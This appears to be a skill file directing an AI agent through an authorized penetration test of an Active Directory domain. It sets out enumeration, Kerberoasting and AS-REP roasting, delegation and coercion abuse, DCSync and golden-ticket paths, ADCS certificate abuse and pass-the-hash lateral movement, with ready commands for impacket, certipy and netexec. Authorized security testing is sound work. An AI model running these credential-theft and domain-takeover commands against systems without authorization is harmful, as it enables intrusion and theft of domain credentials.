---
name: active-directory
description: "Invoke skill when the engagement authorizes testing an Active Directory domain from a foothold or credentialed position: enumeration (users, groups, trusts, ACLs), Kerberos abuse (AS-REP, Kerberoast, delegation), ACL and privilege paths, ADCS misconfiguration, and lateral movement."
---

# Active Directory Testing

Companion to `cloud-k8s` for the identity layer. Standing finding quality gates apply — an AD finding is only real once you show the path to a named principal or a captured hash, not just "LDAP is open".

## Boundaries

- Kerberoasting and AS-REP roasting are offline cracks: capture the hash, crack locally, never hammer the DC.
- Password spraying: one password across many users, respect the lockout policy — read it first (`Get-ADDefaultDomainPasswordPolicy`).
- Do not modify objects (ACLs, group membership) unless the engagement allows it; note the change if you do.

## Phase 1: enumerate

```bash
# unauthenticated first
nxc smb DC --users
nxc ldap DC -u '' -p '' --query "(&(objectClass=user))" --query "(&(objectClass=group))"
```

- Null session, then guest, then any low-priv credential.
- Collect: users, groups, computers, trusts, GPOs, OUs, password policy, `userAccountControl` flags (no-preauth, no-expiry, unconstrained delegation).
- BloodHound is the map: `bloodhound-python -u USER -p PASS -d DOMAIN -ns DC -c All`, then load the zip. Every later step cites a BloodHound edge.

## Phase 2: Kerberos

- **AS-REP roast**: users with `DONT_REQUIRE_PREAUTH`. `impacket-GetNPUsers DOMAIN/ -usersfile users.txt -no-pass -dc-ip DC` → hashcat `-m 18200`.
- **Kerberoast**: any SPN'd account. `impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC -request` → hashcat `-m 13100`. Service accounts are often over-privileged and old.
- **Delegation**: unconstrained (`TRUSTED_FOR_DELEGATION`) → coerce a DC auth and capture; constrained → `S4U2Self`/`S4U2Proxy` to the allowed SPN; RBCD → write `msDS-AllowedToActOnBehalfOfOtherIdentity` on a computer you control.
- **Coercion**: PetitPotam, PrinterBug, DFSCoerce to force a machine account to authenticate to you.

## Phase 3: ACL and privilege paths

- BloodHound edges that matter: `GenericAll`, `GenericWrite`, `WriteDACL`, `WriteOwner`, `ForceChangePassword`, `AddMember`, `AddKeyCredentialLink` (Shadow Credentials), `AllowedToAct`, `DCSync`.
- `WriteDACL` on the domain object → grant yourself DCSync → dump `krbtgt` → golden ticket.
- `GenericWrite` on a user → set an SPN and Kerberoast, or Shadow Credentials.
- `AddMember` on a privileged group → direct.
- `DCSync` rights → `impacket-secretsdump DOMAIN/USER:PASS@DC -just-dc`.

## Phase 4: ADCS

```bash
certipy find -u USER@DOMAIN -p PASS -dc-ip DC -vulnerable
```

- ESC1: template allows requester-supplied SAN + client-auth EKU → request a cert as `administrator`.
- ESC2: any-purpose EKU.
- ESC3: enrollment agent.
- ESC4: writable template.
- ESC8: HTTP enrollment endpoint + NTLM relay → relay a coerced DC auth to the CA.
- ESC7: `ManageCA`/`ManageCertificates` rights.
- Request, then `certipy auth -pfx admin.pfx` → TGT.

## Phase 5: lateral movement

`TARGET`/`RANGE`/`USER`/`NTHASH` are placeholders — substitute real values.

- Pass-the-hash: `nxc smb TARGET -u USER -H NTHASH`.
- Overpass-the-hash / pass-the-ticket with a captured TGT.
- WinRM (`5985`), SMB (`445`), RDP (`3389`) as the transport.
- Check local admin on each host before moving; `nxc smb RANGE -u USER -H HASH` shows `Pwn3d!`.

## Tools

| Tool | Use | Notes |
|---|---|---|
| nxc (netexec) | SMB/LDAP/WinRM sweep | replaces crackmapexec |
| impacket suite | roast, secretsdump, tickets | python |
| bloodhound-python | path mapping | python |
| certipy | ADCS | python |
| hashcat | offline crack | local only |

## Completion self-check

- [ ] password policy read before any spray.
- [ ] every path backed by a BloodHound edge or a captured hash.
- [ ] hashes cracked locally, not by re-auth hammering.
- [ ] the end state named: which principal, which host, which rights.

---
## Worker checklist (every run)

- Restate the intent in one line and do only that; no opportunistic detours.
- One command per hypothesis; write raw output into the task directory before summarising it.
- Record each candidate as a fact with its evidence: command, output, hash file, BloodHound edge.
- Stop on the first environmental failure (missing tool, blocked egress, TLS/proxy) and hand off with one copy-pastable command.
- Respect pacing: 2 req/s per host, one request in flight, unless the scan format needs more.
- Before finishing: list what was tested, what was skipped, and why.
- Never claim a result you did not observe; quote the raw line.

## Penetration testing checklist

- Null/guest/low-priv enumeration, then BloodHound.
- Password policy before any spray.
- AS-REP and Kerberoast, cracked offline.
- Delegation: unconstrained, constrained, RBCD, plus coercion.
- ACL paths to a privileged principal, DCSync last.
- ADCS ESC1-ESC8 via certipy.
- Lateral movement only after local-admin confirmation.
- Prove impact end to end; a suspected pattern is not a finding until the request and response show the outcome.
- Record negative results too: "not vulnerable" with the tested payload is coverage.
